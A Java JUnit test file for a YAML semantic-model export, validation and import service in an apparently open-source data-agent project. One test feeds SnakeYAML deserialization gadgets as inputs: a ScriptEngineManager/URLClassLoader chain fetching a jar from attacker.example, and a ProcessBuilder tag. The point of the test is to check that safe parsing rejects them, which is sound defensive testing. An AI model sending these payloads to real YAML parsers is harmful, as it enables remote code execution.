package io.opendataagent.semantic.model;

import io.opendataagent.config.BusinessDataSourceRouter;
import io.opendataagent.controller.MetadataController;
import io.opendataagent.exception.DataAgentException;
import io.opendataagent.model.entity.dsl.DslAttribute;
import io.opendataagent.model.entity.dsl.DslDataSource;
import io.opendataagent.model.entity.dsl.DslDimension;
import io.opendataagent.model.entity.dsl.DslDimensionValue;
import io.opendataagent.model.entity.dsl.DslEntity;
import io.opendataagent.model.entity.dsl.DslFilter;
import io.opendataagent.model.entity.dsl.DslGoldenCase;
import io.opendataagent.model.entity.dsl.DslMetric;
import io.opendataagent.model.entity.dsl.DslMetricDimension;
import io.opendataagent.model.entity.dsl.DslRelation;
import io.opendataagent.model.entity.dsl.DslSynonym;
import io.opendataagent.semantic.bootstrap.MetadataBootstrapService;
import io.opendataagent.semantic.feedback.BadCaseService;
import io.opendataagent.semantic.metadata.IDslMetaDataService;
import io.opendataagent.semantic.model.SemanticModelYamlModels.MetricSpec;
import io.opendataagent.semantic.model.SemanticModelYamlModels.SemanticModelDocument;
import io.opendataagent.semantic.model.SemanticModelYamlModels.YamlApplyRequest;
import io.opendataagent.semantic.model.SemanticModelYamlModels.YamlApplyResult;
import io.opendataagent.semantic.model.SemanticModelYamlModels.YamlValidateRequest;
import io.opendataagent.semantic.model.SemanticModelYamlModels.YamlValidationResult;
import io.opendataagent.semantic.seed.DslEmbeddingSeedService;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.mockito.ArgumentCaptor;
import org.mockito.Mock;
import org.mockito.junit.jupiter.MockitoExtension;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.transaction.PlatformTransactionManager;
import org.springframework.transaction.TransactionDefinition;
import org.springframework.transaction.support.SimpleTransactionStatus;

import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyBoolean;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.never;
import static org.mockito.Mockito.times;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;

@ExtendWith(MockitoExtension.class)
class SemanticModelYamlServiceTest {

    @Mock
    private IDslMetaDataService metaDataService;
    @Mock
    private JdbcTemplate metaJdbcTemplate;
    @Mock
    private DslEmbeddingSeedService embeddingSeedService;
    @Mock
    private PlatformTransactionManager transactionManager;

    private SemanticModelYamlService service;

    @BeforeEach
    void setUp() {
        service = new SemanticModelYamlService(
                metaDataService,
                metaJdbcTemplate,
                embeddingSeedService,
                transactionManager
        );
    }

    @Test
    void exportValidateAndRoundTripPreservesAllSemanticMetadataAndMasksPasswords() {
        stubRichManufacturingMetadata();

        String yaml = service.exportYaml("manufacturing");
        assertNotNull(yaml);
        assertTrue(yaml.contains("version: '1.0'") || yaml.contains("version: \"1.0\"") || yaml.contains("version: 1.0"));
        assertTrue(yaml.contains("domain: manufacturing"));

        // Plaintext password MUST be masked to env placeholder; existing placeholder preserved; other domain excluded
        assertFalse(yaml.contains("SuperSecretPlaintext123!"));
        assertTrue(yaml.contains("${DATASOURCE_MES_PG_PASSWORD}"));
        assertTrue(yaml.contains("${ANALYTICS_PG_PASSWORD}"));
        assertFalse(yaml.contains("finance_invoice"));

        // Validate exported YAML
        YamlValidationResult validation = service.validateYaml(yaml);
        assertTrue(validation.isValid(), "Exported YAML should be valid, errors: " + validation.getErrors());
        assertTrue(validation.getErrors().isEmpty());
        assertEquals(2, validation.getCounts().get("datasources"));
        assertEquals(2, validation.getCounts().get("entities"));
        assertEquals(3, validation.getCounts().get("attributes"));
        assertEquals(1, validation.getCounts().get("relations"));
        assertEquals(2, validation.getCounts().get("metrics"));
        assertEquals(2, validation.getCounts().get("dimensions"));
        assertEquals(2, validation.getCounts().get("dimensionValues"));
        assertEquals(1, validation.getCounts().get("metricDimensions"));
        assertEquals(3, validation.getCounts().get("filters"));
        assertEquals(1, validation.getCounts().get("synonyms"));
        assertEquals(1, validation.getCounts().get("goldenCases"));

        // Round-trip parse verification
        SemanticModelDocument doc = service.parseDocument(yaml);
        assertEquals("1.0", doc.getVersion());
        assertEquals("manufacturing", doc.getDomain());

        MetricSpec yieldRate = doc.getMetrics().stream()
                .filter(m -> "yield_rate".equals(m.getCode()))
                .findFirst().orElseThrow();
        assertEquals("POSITIVE", yieldRate.getPolarity());
        assertEquals("SUM(work_orders.good_qty)", yieldRate.getNumeratorExpression());
        assertEquals("SUM(work_orders.actual_qty)", yieldRate.getDenominatorExpression());
        assertEquals("work_orders.status = 'COMPLETED'", yieldRate.getFilterExpression());
        assertEquals(List.of("workshop"), yieldRate.getDependentEntities());

        assertTrue(doc.getFilters().stream().anyMatch(f -> "sys_active".equals(f.getCode()) && "SYSTEM".equals(f.getScope())));
        assertTrue(doc.getFilters().stream().anyMatch(f -> "abnormal_order".equals(f.getCode()) && "NAMED".equals(f.getScope())));
        assertTrue(doc.getFilters().stream().anyMatch(f -> "rls_plant".equals(f.getCode()) && "ROW_PERMISSION".equals(f.getScope())));
    }

    @Test
    void safeConstructorBlocksMaliciousYamlTagsAndDuplicateKeys() {
        String scriptEngineGadget = """
                version: "1.0"
                domain: evil
                exploit: !!javax.script.ScriptEngineManager [
                  !!java.net.URLClassLoader [[
                    !!java.net.URL ["http://attacker.example/exploit.jar"]
                  ]]
                ]
                """;
        YamlValidationResult r1 = service.validateYaml(scriptEngineGadget);
        assertFalse(r1.isValid());
        assertTrue(r1.getErrors().stream().anyMatch(e -> e.contains("Safe YAML parsing failed")));
        assertThrows(DataAgentException.class, () -> service.applyYaml(scriptEngineGadget, false));

        String processBuilderGadget = """
                version: "1.0"
                entities:
                  - !!java.lang.ProcessBuilder ["calc"]
                """;
        YamlValidationResult r2 = service.validateYaml(processBuilderGadget);
        assertFalse(r2.isValid());
        assertTrue(r2.getErrors().stream().anyMatch(e -> e.contains("Safe YAML parsing failed")));

        String unknownCustomTag = """
                version: "1.0"
                domain: !evil custom
                """;
        YamlValidationResult r3 = service.validateYaml(unknownCustomTag);
        assertFalse(r3.isValid());

        String duplicateKeysYaml = """
                version: "1.0"
                domain: manufacturing
                domain: hijacked
                """;
        YamlValidationResult r4 = service.validateYaml(duplicateKeysYaml);
        assertFalse(r4.isValid());

        verify(metaJdbcTemplate, never()).update(anyString(), any(Object[].class));
        verify(metaDataService, never()).evictCache();
    }

    @Test
    void validateYamlReportsMissingReferencesInvalidEnumsAndMalformedGoldenCaseDsl() {
        String invalidYaml = """
                version: "2.0"
                domain: manufacturing
                datasources:
                  - code: bad_ds
                    name: Unsupported DB
                    dialect: mysql
                    jdbcUrl: jdbc:mysql://localhost:3306/app
                entities:
                  - code: work_order
                    name: 生产工单
                    physicalTable: work_orders
                attributes:
                  - entityCode: ghost_entity
                    code: attr_1
                    name: 幽灵属性
                    physicalColumn: col_1
                relations:
                  - code: rel_bad
                    sourceEntity: work_order
                    targetEntity: missing_target
                    relationType: INVALID_REL_TYPE
                    joinCondition: work_orders.id = missing.id
                metrics:
                  - code: bad_metric
                    name: 错误指标
                    entityCode: unknown_entity
                    expression: SUM(x)
                    dependentEntities: [ghost_dep]
                    polarity: SIDEWAYS
                dimensions:
                  - code: bad_dim
                    name: 错误维度
                    entityCode: unknown_dim_entity
                    physicalColumn: t.c
                dimensionValues:
                  - dimensionCode: missing_dim
                    valueCode: V1
                    valueName: 值1
                    physicalValue: V1
                metricDimensions:
                  - metricCode: missing_metric
                    dimensionCode: missing_dim
                filters:
                  - code: bad_filter
                    name: 非法作用域
                    entityCode: missing_filter_entity
                    scope: INVALID_SCOPE
                    expression: "1 = 1"
                synonyms:
                  - synonymText: 不存在指标
                    objectType: METRIC
                    objectCode: ghost_metric
                goldenCases:
                  - code: gc_bad_json
                    question: 错误JSON
                    dslJson: "{not-valid-json"
                  - code: gc_empty_obj
                    question: 空对象
                    dslJson: "{}"
                """;

        YamlValidationResult result = service.validateYaml(invalidYaml);
        assertFalse(result.isValid());
        List<String> errors = result.getErrors();

        assertTrue(errors.stream().anyMatch(e -> e.contains("Unsupported schema version '2.0'")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("datasources[0].dialect 'mysql'")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("datasources[0].jdbcUrl")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("attributes[0]") && e.contains("ghost_entity")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("relations[0]") && e.contains("missing_target")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("relations[0].relationType 'INVALID_REL_TYPE'")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("metrics[0]") && e.contains("unknown_entity")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("metrics[0]") && e.contains("ghost_dep")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("metrics[0].polarity 'SIDEWAYS'")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("dimensions[0]") && e.contains("unknown_dim_entity")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("dimensionValues[0]") && e.contains("missing_dim")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("metricDimensions[0]") && e.contains("missing_metric")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("metricDimensions[0]") && e.contains("missing_dim")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("filters[0].scope 'INVALID_SCOPE'")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("filters[0]") && e.contains("missing_filter_entity")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("synonyms[0]") && e.contains("ghost_metric")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("goldenCases[0].dslJson")), () -> "errors=" + errors);
        assertTrue(errors.stream().anyMatch(e -> e.contains("goldenCases[1].dslJson")), () -> "errors=" + errors);
    }

    @Test
    void applyYamlUpsertsIdempotentlyInTransactionEvictsCacheAndOptionallyReindexes() {
        String validYaml = """
                version: "1.0"
                domain: manufacturing
                datasources:
                  - code: mes_pg
                    name: MES PG
                    dialect: postgresql
                    jdbcUrl: jdbc:postgresql://localhost:5432/mes
                    username: reader
                    password: ${MES_PASSWORD}
                entities:
                  - code: workshop
                    name: 车间
                    datasource: mes_pg
                    physicalTable: workshops
                    primaryKey: id
                  - code: work_order
                    name: 生产工单
                    datasource: mes_pg
                    physicalTable: work_orders
                    primaryKey: id
                    defaultTimeColumn: order_date
                attributes:
                  - entityCode: work_order
                    code: actual_qty
                    name: 实际产量
                    physicalColumn: actual_qty
                    dataType: int
                    type: MEASURE
                    aggregatable: true
                relations:
                  - code: rel_wo_ws
                    sourceEntity: work_order
                    targetEntity: workshop
                    relationType: MANY_TO_ONE
                    joinType: LEFT JOIN
                    joinCondition: work_orders.workshop_id = workshops.id
                    priority: 10
                metrics:
                  - code: total_output
                    name: 总产量
                    entityCode: work_order
                    aggregationType: SUM
                    expression: SUM(work_orders.actual_qty)
                    polarity: POSITIVE
                dimensions:
                  - code: workshop_name
                    name: 车间
                    entityCode: workshop
                    physicalColumn: workshops.workshop_name
                    type: ENUM
                dimensionValues:
                  - dimensionCode: workshop_name
                    valueCode: 冲压车间
                    valueName: 冲压车间
                    physicalValue: 冲压车间
                metricDimensions:
                  - metricCode: total_output
                    dimensionCode: workshop_name
                    relationType: GROUP
                    required: false
                filters:
                  - code: rls_ws
                    name: 车间行权限
                    entityCode: workshop
                    scope: ROW_PERMISSION
                    expression: "workshops.plant_area = :user.plantArea"
                synonyms:
                  - synonymText: 产出量
                    objectType: METRIC
                    objectCode: total_output
                    standardName: 总产量
                goldenCases:
                  - code: gc_total_output
                    question: 总产量是多少？
                    intent: METRIC_QUERY
                    dslJson: '{"metric":"total_output","entity":"work_order"}'
                """;

        when(transactionManager.getTransaction(any(TransactionDefinition.class)))
                .thenReturn(new SimpleTransactionStatus());
        when(metaJdbcTemplate.update(anyString(), any(Object[].class))).thenReturn(1);
        when(embeddingSeedService.reindex(false)).thenReturn(Map.of("dsl_entity", 2, "dsl_metric", 1));

        // First apply with reindex=true
        YamlApplyResult first = service.applyYaml(validYaml, true);
        assertTrue(first.isOk());
        assertEquals("1.0", first.getVersion());
        assertEquals("manufacturing", first.getDomain());
        assertEquals(1, first.getUpserted().get("datasources"));
        assertEquals(2, first.getUpserted().get("entities"));
        assertEquals(1, first.getUpserted().get("attributes"));
        assertEquals(1, first.getUpserted().get("relations"));
        assertEquals(1, first.getUpserted().get("metrics"));
        assertEquals(1, first.getUpserted().get("dimensions"));
        assertEquals(1, first.getUpserted().get("dimensionValues"));
        assertEquals(1, first.getUpserted().get("metricDimensions"));
        assertEquals(1, first.getUpserted().get("filters"));
        assertEquals(1, first.getUpserted().get("synonyms"));
        assertEquals(1, first.getUpserted().get("goldenCases"));
        assertEquals(12, first.getTotalUpserted());
        assertTrue(first.isReindexed());
        assertEquals(2, first.getReindexCounts().get("dsl_entity"));

        // Verify all SQL statements are idempotent INSERT INTO data_agent.dsl_* ... ON CONFLICT ... DO UPDATE (no DELETE/TRUNCATE)
        ArgumentCaptor<String> sqlCaptor = ArgumentCaptor.forClass(String.class);
        verify(metaJdbcTemplate, times(12)).update(sqlCaptor.capture(), any(Object[].class));
        for (String sql : sqlCaptor.getAllValues()) {
            assertTrue(sql.contains("INSERT INTO data_agent.dsl_"), "Must target data_agent.dsl_*: " + sql);
            assertTrue(sql.contains("ON CONFLICT") && sql.contains("DO UPDATE"), "Must be idempotent UPSERT: " + sql);
            assertFalse(sql.toUpperCase().contains("DELETE FROM"));
            assertFalse(sql.toUpperCase().contains("TRUNCATE"));
        }
        verify(transactionManager, times(1)).commit(any());
        verify(metaDataService, times(1)).evictCache();
        verify(embeddingSeedService, times(1)).reindex(false);

        // Second idempotent apply with reindex=false
        YamlApplyResult second = service.applyYaml(validYaml, false);
        assertTrue(second.isOk());
        assertEquals(12, second.getTotalUpserted());
        assertFalse(second.isReindexed());
        verify(metaDataService, times(2)).evictCache();
        verify(embeddingSeedService, times(1)).reindex(anyBoolean());
    }

    @Test
    void manufacturingExampleYamlMatchesDemoSqlAndValidatesCleanly() throws Exception {
        Path examplePath = Path.of("examples/semantic-model-manufacturing.yaml");
        assertTrue(Files.isRegularFile(examplePath), "Missing example file: " + examplePath.toAbsolutePath());

        String yamlContent = Files.readString(examplePath, StandardCharsets.UTF_8);
        YamlValidationResult result = service.validateYaml(yamlContent);

        assertTrue(result.isValid(), "Example YAML must validate cleanly, errors: " + result.getErrors());
        assertTrue(result.getErrors().isEmpty());
        assertTrue(result.getWarnings().isEmpty(), "Example YAML should have no warnings: " + result.getWarnings());

        // Exact equivalence with docker/initdb/03_demo_manufacturing.sql (v0.6.0 MES/QMS/EAM suite)
        assertEquals(0, result.getCounts().get("datasources"));
        assertEquals(6, result.getCounts().get("entities"));
        assertEquals(42, result.getCounts().get("attributes"));
        assertEquals(7, result.getCounts().get("relations"));
        assertEquals(17, result.getCounts().get("metrics"));
        assertEquals(15, result.getCounts().get("dimensions"));
        assertEquals(29, result.getCounts().get("dimensionValues"));
        assertEquals(32, result.getCounts().get("metricDimensions"));
        assertEquals(4, result.getCounts().get("filters"));
        assertEquals(24, result.getCounts().get("synonyms"));
        assertEquals(10, result.getCounts().get("goldenCases"));
    }

    @Test
    void metadataControllerDelegatesYamlEndpointsCleanly() {
        SemanticModelYamlService yamlServiceMock = mock(SemanticModelYamlService.class);
        MetadataController controller = new MetadataController(
                metaDataService,
                embeddingSeedService,
                mock(BadCaseService.class),
                mock(BusinessDataSourceRouter.class),
                mock(MetadataBootstrapService.class),
                yamlServiceMock
        );

        when(yamlServiceMock.exportYaml("manufacturing")).thenReturn("version: '1.0'\ndomain: manufacturing\n");
        assertEquals("version: '1.0'\ndomain: manufacturing\n", controller.exportSemanticModelYaml("manufacturing"));

        YamlValidateRequest validateReq = new YamlValidateRequest();
        validateReq.setYaml("version: '1.0'\n");
        YamlValidationResult expectedVal = new YamlValidationResult(true, List.of(), List.of(), Map.of("entities", 0));
        when(yamlServiceMock.validateYaml("version: '1.0'\n")).thenReturn(expectedVal);
        assertEquals(expectedVal, controller.validateSemanticModelYaml(validateReq));

        YamlApplyRequest applyReq = new YamlApplyRequest();
        applyReq.setYaml("version: '1.0'\n");
        applyReq.setReindex(true);
        YamlApplyResult expectedApply = new YamlApplyResult();
        expectedApply.setOk(true);
        expectedApply.setReindexed(true);
        when(yamlServiceMock.applyYaml("version: '1.0'\n", true)).thenReturn(expectedApply);
        assertEquals(expectedApply, controller.applySemanticModelYaml(applyReq));
    }

    private void stubRichManufacturingMetadata() {
        DslDataSource ds1 = new DslDataSource();
        ds1.setDatasourceCode("mes_pg");
        ds1.setDatasourceName("MES PostgreSQL");
        ds1.setDialect("postgresql");
        ds1.setJdbcUrl("jdbc:postgresql://localhost:5432/mes");
        ds1.setUsername("reader");
        ds1.setPassword("SuperSecretPlaintext123!");
        ds1.setReadOnly(true);
        ds1.setMaxPoolSize(10);
        ds1.setStatementTimeoutMs(10000);
        ds1.setMaxRows(500);
        ds1.setIsEnabled(true);

        DslDataSource ds2 = new DslDataSource();
        ds2.setDatasourceCode("analytics_pg");
        ds2.setDatasourceName("Analytics PostgreSQL");
        ds2.setDialect("postgresql");
        ds2.setJdbcUrl("jdbc:postgresql://localhost:5432/analytics");
        ds2.setUsername("ro");
        ds2.setPassword("${ANALYTICS_PG_PASSWORD}");
        ds2.setReadOnly(true);
        ds2.setIsEnabled(true);

        when(metaDataService.getAllEnabledDataSources()).thenReturn(List.of(ds1, ds2));

        DslEntity workshop = new DslEntity();
        workshop.setEntityCode("workshop");
        workshop.setEntityName("车间");
        workshop.setEntityType("ENTITY");
        workshop.setDatasourceCode("mes_pg");
        workshop.setDomainCode("manufacturing");
        workshop.setPhysicalTable("workshops");
        workshop.setPrimaryKey("id");

        DslEntity workOrder = new DslEntity();
        workOrder.setEntityCode("work_order");
        workOrder.setEntityName("生产工单");
        workOrder.setEntityType("ENTITY");
        workOrder.setDatasourceCode("analytics_pg");
        workOrder.setDomainCode("manufacturing");
        workOrder.setPhysicalTable("work_orders");
        workOrder.setPrimaryKey("id");
        workOrder.setDefaultTimeColumn("order_date");

        DslEntity otherDomain = new DslEntity();
        otherDomain.setEntityCode("finance_invoice");
        otherDomain.setEntityName("财务发票");
        otherDomain.setDomainCode("finance");
        otherDomain.setPhysicalTable("invoices");

        when(metaDataService.getAllEntities()).thenReturn(List.of(workshop, workOrder, otherDomain));

        DslAttribute a1 = new DslAttribute();
        a1.setEntityCode("workshop");
        a1.setAttributeCode("workshop_name");
        a1.setAttributeName("车间名称");
        a1.setPhysicalColumn("workshop_name");
        a1.setDataType("varchar");
        a1.setIsQueryable(true);
        a1.setIsAggregatable(false);

        DslAttribute a2 = new DslAttribute();
        a2.setEntityCode("work_order");
        a2.setAttributeCode("actual_qty");
        a2.setAttributeName("实际产量");
        a2.setPhysicalColumn("actual_qty");
        a2.setDataType("int");
        a2.setAttributeType("MEASURE");
        a2.setIsQueryable(true);
        a2.setIsAggregatable(true);

        DslAttribute a3 = new DslAttribute();
        a3.setEntityCode("work_order");
        a3.setAttributeCode("shift");
        a3.setAttributeName("班次");
        a3.setPhysicalColumn("shift");
        a3.setDataType("varchar");
        a3.setIsQueryable(true);
        a3.setIsAggregatable(false);

        when(metaDataService.getAttributesByEntityCode("workshop")).thenReturn(List.of(a1));
        when(metaDataService.getAttributesByEntityCode("work_order")).thenReturn(List.of(a2, a3));

        DslRelation rel = new DslRelation();
        rel.setRelationCode("rel_wo_workshop");
        rel.setSourceEntity("work_order");
        rel.setTargetEntity("workshop");
        rel.setRelationType("MANY_TO_ONE");
        rel.setJoinType("LEFT JOIN");
        rel.setJoinCondition("work_orders.workshop_id = workshops.id");
        rel.setPriority(10);
        when(metaDataService.getAllRelations()).thenReturn(List.of(rel));

        DslMetric m1 = new DslMetric();
        m1.setMetricCode("total_output");
        m1.setMetricName("总产量");
        m1.setEntityCode("work_order");
        m1.setAggregationType("SUM");
        m1.setExpression("SUM(work_orders.actual_qty)");
        m1.setUnit("件");
        m1.setPrecisionValue(0);
        m1.setResultType("INTEGER");
        m1.setPolarity("POSITIVE");

        DslMetric m2 = new DslMetric();
        m2.setMetricCode("yield_rate");
        m2.setMetricName("良品率");
        m2.setEntityCode("work_order");
        m2.setAggregationType("RATIO");
        m2.setExpression("ROUND(SUM(work_orders.good_qty) * 100.0 / NULLIF(SUM(work_orders.actual_qty), 0), 2)");
        m2.setFilterExpression("work_orders.status = 'COMPLETED'");
        m2.setDependentEntities("workshop");
        m2.setUnit("%");
        m2.setPrecisionValue(2);
        m2.setResultType("NUMBER");
        m2.setPolarity("POSITIVE");
        m2.setNumeratorExpression("SUM(work_orders.good_qty)");
        m2.setDenominatorExpression("SUM(work_orders.actual_qty)");

        when(metaDataService.getAllMetrics()).thenReturn(List.of(m1, m2));

        DslDimension d1 = new DslDimension();
        d1.setDimensionCode("workshop_name");
        d1.setDimensionName("车间");
        d1.setEntityCode("workshop");
        d1.setAttributeCode("workshop_name");
        d1.setDimensionType("ENUM");
        d1.setPhysicalColumn("workshops.workshop_name");
        d1.setIsQueryable(true);

        DslDimension d2 = new DslDimension();
        d2.setDimensionCode("shift");
        d2.setDimensionName("班次");
        d2.setEntityCode("work_order");
        d2.setAttributeCode("shift");
        d2.setDimensionType("ENUM");
        d2.setPhysicalColumn("work_orders.shift");
        d2.setIsQueryable(true);

        when(metaDataService.getAllDimensions()).thenReturn(List.of(d1, d2));

        DslDimensionValue dv1 = new DslDimensionValue();
        dv1.setDimensionCode("shift");
        dv1.setValueCode("DAY");
        dv1.setValueName("白班");
        dv1.setPhysicalValue("DAY");

        DslDimensionValue dv2 = new DslDimensionValue();
        dv2.setDimensionCode("shift");
        dv2.setValueCode("NIGHT");
        dv2.setValueName("夜班");
        dv2.setPhysicalValue("NIGHT");

        when(metaDataService.getDimensionValuesByCodes(List.of("workshop_name", "shift"))).thenReturn(List.of(dv1, dv2));

        DslMetricDimension md = new DslMetricDimension();
        md.setMetricCode("total_output");
        md.setDimensionCode("workshop_name");
        md.setRelationType("GROUP");
        md.setIsRequired(false);
        when(metaDataService.getMetricDimensionsByMetricCode("total_output")).thenReturn(List.of(md));
        when(metaDataService.getMetricDimensionsByMetricCode("yield_rate")).thenReturn(List.of());

        DslFilter fSys = new DslFilter();
        fSys.setFilterCode("sys_active");
        fSys.setFilterName("有效记录");
        fSys.setEntityCode("work_order");
        fSys.setFilterScope(DslFilter.SCOPE_SYSTEM);
        fSys.setIsSystem(true);
        fSys.setExpression("work_orders.status <> 'CANCELLED'");

        DslFilter fNamed = new DslFilter();
        fNamed.setFilterCode("abnormal_order");
        fNamed.setFilterName("异常工单");
        fNamed.setEntityCode("work_order");
        fNamed.setFilterScope(DslFilter.SCOPE_NAMED);
        fNamed.setIsSystem(false);
        fNamed.setExpression("work_orders.status = 'DELAYED'");

        DslFilter fRls = new DslFilter();
        fRls.setFilterCode("rls_plant");
        fRls.setFilterName("厂区隔离");
        fRls.setEntityCode("workshop");
        fRls.setFilterScope(DslFilter.SCOPE_ROW_PERMISSION);
        fRls.setIsSystem(false);
        fRls.setExpression("workshops.plant_area = :user.plantArea");

        when(metaDataService.getSystemFilters("workshop")).thenReturn(List.of());
        when(metaDataService.getSystemFilters("work_order")).thenReturn(List.of(fSys));
        when(metaDataService.getRowPermissionFilters("workshop")).thenReturn(List.of(fRls));
        when(metaDataService.getRowPermissionFilters("work_order")).thenReturn(List.of());
        when(metaDataService.getAllNamedFilters()).thenReturn(List.of(fNamed));

        DslSynonym syn = new DslSynonym();
        syn.setSynonymText("产出量");
        syn.setObjectType("METRIC");
        syn.setObjectCode("total_output");
        syn.setStandardName("总产量");
        when(metaDataService.getAllSynonyms()).thenReturn(List.of(syn));

        DslGoldenCase gc = new DslGoldenCase();
        gc.setCaseCode("gc_total_output");
        gc.setQuestion("总产量是多少？");
        gc.setIntent("METRIC_QUERY");
        gc.setDslJson("{\"metric\":\"total_output\",\"entity\":\"work_order\"}");
        gc.setSource("SEED");
        when(metaDataService.getAllGoldenCases()).thenReturn(List.of(gc));
    }
}
